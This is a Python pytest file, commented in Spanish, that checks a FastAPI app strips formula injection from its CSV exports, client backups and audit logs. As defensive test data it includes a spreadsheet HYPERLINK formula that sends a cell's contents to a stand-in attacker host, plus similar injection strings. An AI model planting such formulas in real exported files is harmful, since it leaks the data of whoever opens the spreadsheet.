"""CSV sin inyección de fórmulas (T04): ninguna celda que empiece con
``=``, ``+``, ``-``, ``@``, tab o CR llega a la planilla como fórmula."""
import csv
import io
import zipfile

import pytest
from fastapi.testclient import TestClient
from sqlalchemy import select

from app.core.csv_seguro import generar_csv, neutralizar_celda
from app.core.security import create_access_token, hash_password
from app.db.base import Base
from app.db.session import SessionLocal, engine
from app.main import app
from app.models import Auditoria, Cliente, Usuario
from app.models.usuario import RolUsuario

PASSWORD = "Clave1234"
FORMULA = "=1+1"
HYPERLINK = '=HYPERLINK("http://malo.example/?d="&A1,"click")'


@pytest.mark.parametrize("inicio", ["=", "+", "-", "@", "\t", "\r"])
def test_neutraliza_inicios_peligrosos(inicio):
    assert neutralizar_celda(inicio + "1+1") == "'" + inicio + "1+1"


@pytest.mark.parametrize("valor", ["  =1+1", " +cmd", "   @SUM(A1)", " 	=1+1"])
def test_neutraliza_formulas_con_espacios_delante(valor):
    assert neutralizar_celda(valor) == "'" + valor


@pytest.mark.parametrize("valor", ["Ana", "a=b", "", 5, -5, None, 1.5])
def test_deja_igual_lo_inofensivo(valor):
    assert neutralizar_celda(valor) == valor


def test_generar_csv_neutraliza_encabezado_y_filas():
    texto = generar_csv(["=a", "b"], [[FORMULA, -3], ["@x", "ok"]])
    filas = list(csv.reader(io.StringIO(texto)))
    assert filas == [["'=a", "b"], ["'=1+1", "-3"], ["'@x", "ok"]]


@pytest.fixture
def datos():
    Base.metadata.drop_all(engine)
    Base.metadata.create_all(engine)
    with SessionLocal() as db:
        admin = Usuario(
            nombre="Admin", apellido="Taller", email="admin@x.com",
            password_hash=hash_password(PASSWORD),
            rol=RolUsuario.administrador, taller_id=1,
        )
        superadmin = Usuario(
            nombre="Super", apellido="Admin", email="super@x.com",
            password_hash=hash_password(PASSWORD), rol=RolUsuario.superadmin,
        )
        cliente = Cliente(nombre=FORMULA, apellido="Perez", dni="10000001", taller_id=1)
        db.add_all([admin, superadmin, cliente])
        db.commit()
        return {
            "admin": {"Authorization": "Bearer " + create_access_token(admin.id)},
            "superadmin": {"Authorization": "Bearer " + create_access_token(superadmin.id)},
        }


@pytest.fixture
def api():
    with TestClient(app) as cliente:
        yield cliente


def _celdas(texto: str) -> list[str]:
    return [c for fila in csv.reader(io.StringIO(texto)) for c in fila]


def test_respaldo_neutraliza_formulas(api, datos):
    r = api.get("/api/v1/taller/respaldo", headers=datos["admin"])
    assert r.status_code == 200
    with zipfile.ZipFile(io.BytesIO(r.content)) as respaldo:
        celdas = _celdas(respaldo.read("clientes.csv").decode("utf-8-sig"))
    assert "'" + FORMULA in celdas
    assert FORMULA not in celdas


@pytest.mark.parametrize(
    ("ruta", "rol"),
    [
        ("/api/v1/plataforma/auditoria/exportar", "superadmin"),
        ("/api/v1/taller/auditoria/exportar", "admin"),
    ],
)
def test_auditoria_exportada_neutraliza_formulas(api, datos, ruta, rol):
    with SessionLocal() as db:
        db.add(Auditoria(
            taller_id=1, usuario_email=FORMULA, metodo="POST",
            ruta="/api/v1/clientes", estado_http=201,
        ))
        db.commit()
    r = api.get(ruta, headers=datos[rol])
    assert r.status_code == 200
    celdas = _celdas(r.content.decode("utf-8-sig"))
    assert "'" + FORMULA in celdas
    assert FORMULA not in celdas


def _emails_auditados() -> list[str | None]:
    with SessionLocal() as db:
        return list(db.scalars(
            select(Auditoria.usuario_email).where(Auditoria.ruta == "/api/v1/auth/login")
        ))


def test_login_con_email_invalido_no_se_audita_el_texto(api, datos):
    r = api.post("/api/v1/auth/login", json={"email": HYPERLINK, "password": "x"})
    assert r.status_code == 422
    assert _emails_auditados() == [None]


def test_login_con_email_valido_se_audita(api, datos):
    api.post("/api/v1/auth/login", json={"email": "nadie@x.com", "password": "x"})
    assert _emails_auditados() == ["nadie@x.com"]
